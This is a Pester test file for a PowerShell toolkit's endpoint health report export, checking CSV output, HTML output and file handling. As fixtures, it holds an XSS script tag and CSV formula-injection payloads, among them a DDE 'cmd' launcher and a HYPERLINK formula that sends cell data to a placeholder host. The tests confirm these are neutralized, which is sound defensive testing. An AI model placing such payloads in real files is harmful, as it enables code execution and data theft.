[System.Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSAvoidUsingComputerNameHardcoded', '', Justification = 'Tests use fictional computer names as fixtures; nothing is contacted.')]
[System.Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSUseShouldProcessForStateChangingFunctions', '', Justification = 'Test factory functions only build in-memory objects.')]
param()

BeforeAll {
    . (Join-Path -Path $PSScriptRoot -ChildPath 'TestHelpers.ps1')
    Import-ToolkitForTest

    function New-HealthRow {
        param(
            [string]$ComputerName,
            [string]$Status,
            [string[]]$Issues = @(),
            [string[]]$Notes = @()
        )
        [pscustomobject]@{
            PSTypeName             = 'WinAdminToolkit.EndpointHealth'
            ComputerName           = $ComputerName
            Status                 = $Status
            BitLockerProtection    = 'On'
            SystemDriveFreePercent = 42.5
            DiskHealth             = 'Healthy'
            PhysicalDisks          = @('Disk A (SSD): Healthy', 'Disk B (HDD): Healthy')
            LastUpdateInstalled    = [datetime]'2026-11-10'
            PendingReboot          = $false
            UptimeDays             = 2.5
            Issues                 = $Issues
            Notes                  = $Notes
        }
    }

    $script:Rows = @(
        New-HealthRow -ComputerName 'WKS-01' -Status 'OK'
        New-HealthRow -ComputerName 'WKS-02' -Status 'Attention' -Issues @('Reboot pending: Windows Update.', '<script>alert(1)</script>')
        New-HealthRow -ComputerName 'WKS-03' -Status 'Unreachable' -Notes @('WinRM cannot complete the operation.')
    )
}

AfterAll {
    Remove-ToolkitTestState
}

Describe 'Export-EndpointHealthReport' {
    It 'writes a CSV and an HTML file and returns both' {
        $files = @($script:Rows | Export-EndpointHealthReport -Path $TestDrive -BaseName 'both')

        $files.Count | Should -Be 2
        $files.Name | Should -Be @('both.csv', 'both.html')
        Join-Path $TestDrive 'both.csv' | Should -Exist
        Join-Path $TestDrive 'both.html' | Should -Exist
    }

    It 'flattens array properties in the CSV' {
        $null = $script:Rows | Export-EndpointHealthReport -Path $TestDrive -BaseName 'flat' -Format Csv
        $csv = @(Import-Csv -Path (Join-Path $TestDrive 'flat.csv'))

        $csv.Count | Should -Be 3
        $csv[0].PhysicalDisks | Should -Be 'Disk A (SSD): Healthy; Disk B (HDD): Healthy'
        $csv[1].Issues | Should -Be 'Reboot pending: Windows Update.; <script>alert(1)</script>'
        $csv[0].LastUpdateInstalled | Should -Be '2026-11-10 00:00:00'
    }

    It 'neutralizes spreadsheet formulas in CSV text values but keeps numbers' {
        $row = New-HealthRow -ComputerName 'WKS-04' -Status 'Attention' -Issues @('+cmd|'' /C calc''!A0', 'Plain text') -Notes @("`tTabbed")
        $row.BitLockerProtection = '=HYPERLINK("http://example.invalid/?x="&A1,"click")'
        $row.DiskHealth = '@SUM(1+1)'
        $row.PhysicalDisks = @('-2+3+cmd|'' /C calc''!A0 (SSD): Healthy')
        $row.SystemDriveFreePercent = -1.5

        $null = $row | Export-EndpointHealthReport -Path $TestDrive -BaseName 'formulas' -Format Csv
        $csv = Import-Csv -Path (Join-Path $TestDrive 'formulas.csv')

        $csv.BitLockerProtection | Should -BeExactly '''=HYPERLINK("http://example.invalid/?x="&A1,"click")'
        $csv.DiskHealth | Should -BeExactly '''@SUM(1+1)'
        $csv.Issues | Should -BeExactly '''+cmd|'' /C calc''!A0; Plain text'
        $csv.PhysicalDisks | Should -BeExactly '''-2+3+cmd|'' /C calc''!A0 (SSD): Healthy'
        $csv.Notes | Should -BeExactly "'`tTabbed"
        $csv.SystemDriveFreePercent | Should -Be '-1.5'
        $csv.ComputerName | Should -BeExactly 'WKS-04'
    }

    It 'HTML-encodes values and summarizes status counts' {
        $null = $script:Rows | Export-EndpointHealthReport -Path $TestDrive -BaseName 'page' -Format Html -Title 'Lab <Report>'
        $html = Get-Content -Path (Join-Path $TestDrive 'page.html') -Raw

        $html | Should -Match '&lt;script&gt;alert\(1\)&lt;/script&gt;'
        $html | Should -Not -Match '<script>'
        $html | Should -Match '<title>Lab &lt;Report&gt;</title>'
        $html | Should -Match '<b>1</b>Attention'
        $html | Should -Match 'class="status-unreachable"'
        $html | Should -Not -Match 'https?://'
    }

    It 'lists computers that need attention first' {
        $null = $script:Rows | Export-EndpointHealthReport -Path $TestDrive -BaseName 'order' -Format Html
        $html = Get-Content -Path (Join-Path $TestDrive 'order.html') -Raw

        $html.IndexOf('WKS-02') | Should -BeLessThan $html.IndexOf('WKS-03')
        $html.IndexOf('WKS-03') | Should -BeLessThan $html.IndexOf('WKS-01')
    }

    It 'creates the output directory when it does not exist' {
        $target = Join-Path $TestDrive 'reports/daily'
        $null = $script:Rows | Export-EndpointHealthReport -Path $target -BaseName 'nested' -Format Csv
        Join-Path $target 'nested.csv' | Should -Exist
    }

    It 'writes nothing with -WhatIf' {
        $target = Join-Path $TestDrive 'whatif'
        $output = $script:Rows | Export-EndpointHealthReport -Path $target -BaseName 'preview' -WhatIf

        $output | Should -BeNullOrEmpty
        $target | Should -Not -Exist
    }

    It 'warns and writes nothing when there is no input' {
        $output = @() | Export-EndpointHealthReport -Path $TestDrive -BaseName 'empty' -WarningVariable warnings -WarningAction SilentlyContinue

        $output | Should -BeNullOrEmpty
        $warnings | Should -Not -BeNullOrEmpty
        Join-Path $TestDrive 'empty.csv' | Should -Not -Exist
    }
}
